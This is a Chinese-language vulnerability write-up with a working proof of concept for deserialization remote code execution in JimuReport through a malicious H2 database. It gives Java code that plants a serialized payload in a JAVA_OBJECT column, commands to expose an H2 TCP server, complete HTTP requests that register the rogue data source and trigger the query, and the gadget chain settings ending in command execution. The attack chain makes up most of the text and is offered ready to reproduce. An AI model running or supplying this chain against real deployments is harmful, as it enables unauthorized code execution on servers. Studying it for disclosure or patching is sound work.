# H2 deserialization RCE

## 影响版本

latest(2.5.6.1)，需要开启h2依赖

## 漏洞原理

在`h2database`中，属性`h2.serializeJavaObject`默认为true，也就是说Java 对象序列化功能默认是启用的，如果攻击者将库中某个表的`JAVA_OBJECT`列的第一条值插入恶意16进制反序列化数据，然后执行SQL查询该值，那么h2会自动将其反序列化成对象，造成反序列化漏洞。

在`jimureport`后台中可以新增数据源，攻击者可以将其搭建的恶意`h2database`作为数据源，插入恶意反序列化数据，然后查询该值，则会造成RCE

## POC

初始化数据库，创建表`t`和`JAVA_OBJECT`类型的列`x`，插入反序列化数据

```java
import java.sql.*; import java.nio.file.*;


public class Mk { public static void main(String[] a) throws Exception {
  //payload.hex为生成的16进制反序列化数据
  String hex = new String(Files.readAllBytes(Paths.get("/tmp/h2srv/payload.hex"))).trim();
  Class.forName("org.h2.Driver");
  // 直接用 H2 自带驱动建 file 库：/tmp/h2srv/jo.mv.db
  try (Connection c = DriverManager.getConnection("jdbc:h2:/tmp/h2srv/jo","sa","")) {
    Statement s = c.createStatement();
    s.execute("CREATE TABLE IF NOT EXISTS t(x JAVA_OBJECT)");
    s.execute("DELETE FROM t");
    // 关键：十六进制字符串字面量，H2 1.4.197 会把它解析成 JAVA_OBJECT 的字节
    s.execute("INSERT INTO t VALUES ('" + hex + "')");
    ResultSet rs = s.executeQuery("SELECT COUNT(*) FROM t"); rs.next();
    System.out.println("rows=" + rs.getInt(1));
  }
} }
```

编译为class，需要用到h2依赖

```bash
H2=/tmp/jm-latest/libs/h2-1.4.197.jar
/usr/lib/jvm/jdk-17.0.17/bin/javac -cp "$H2" -d /tmp/h2srv /tmp/h2srv/Mk.java
/usr/lib/jvm/jdk-17.0.17/bin/java -cp "$H2:/tmp/h2srv" Mk
```

启动h2服务

```bash
/usr/lib/jvm/jdk-17.0.17/bin/java -cp "$H2" org.h2.tools.Server -tcp -tcpPort 9092 -tcpAllowOthers -baseDir /tmp/h2srv
```

随后添加数据源

```http
POST /jmreport/addDataSource HTTP/1.1
Host: 192.168.239.133:18097
Content-Length: 186
X-Access-Token: 1ab2402b-459e-47c0-8ad8-b197eed8fcdc
X-Sign: AD4D0A36C0540DD75D58CEDC8E5A7923
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json;charset=UTF-8
token: 1ab2402b-459e-47c0-8ad8-b197eed8fcdc
X-TIMESTAMP: 1797500066919
Origin: http://192.168.239.133:18097
Referer: http://192.168.239.133:18097/doLogin?username=admin&password=123456
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive

{"id":"","reportId":"","code":"","name":"evilh2","type":"report","dbType":"H2","dbDriver":"org.h2.Driver","dbUrl":"jdbc:h2:tcp://192.168.239.133:9092/jo","dbUsername":"sa","dbPassword":""}
```

查询

```http
POST /jmreport/loadTableData HTTP/1.1
Host: 192.168.239.133:18097
Content-Length: 99
X-Access-Token: 1ab2402b-459e-47c0-8ad8-b197eed8fcdc
X-Sign: 747F37A0FFCE1164F648E295FF16851F
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json;charset=UTF-8
token: 1ab2402b-459e-47c0-8ad8-b197eed8fcdc
X-TIMESTAMP: 1797502124273
Origin: http://192.168.239.133:18097
Referer: http://192.168.239.133:18097/doLogin?username=admin&password=123456
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive

{"dbSource":"1293474937588592640","sql":"select x from t","tableName":"t","pageNo":1,"pageSize":10}
```

反序列化链用的是java-chains中的，注意还需要在JavaNativePayload那一栏中的SUID overrides参数填入org.springframework.aop.framework.DefaultAdvisorChainFactory=273003553246259276

```
Chain IDs
JavaNativePayload
EventListenerListToStringHighJDK
JacksonToString
TWrapHighVersion
TemplatesImpl2
BytecodeConvert
Exec
```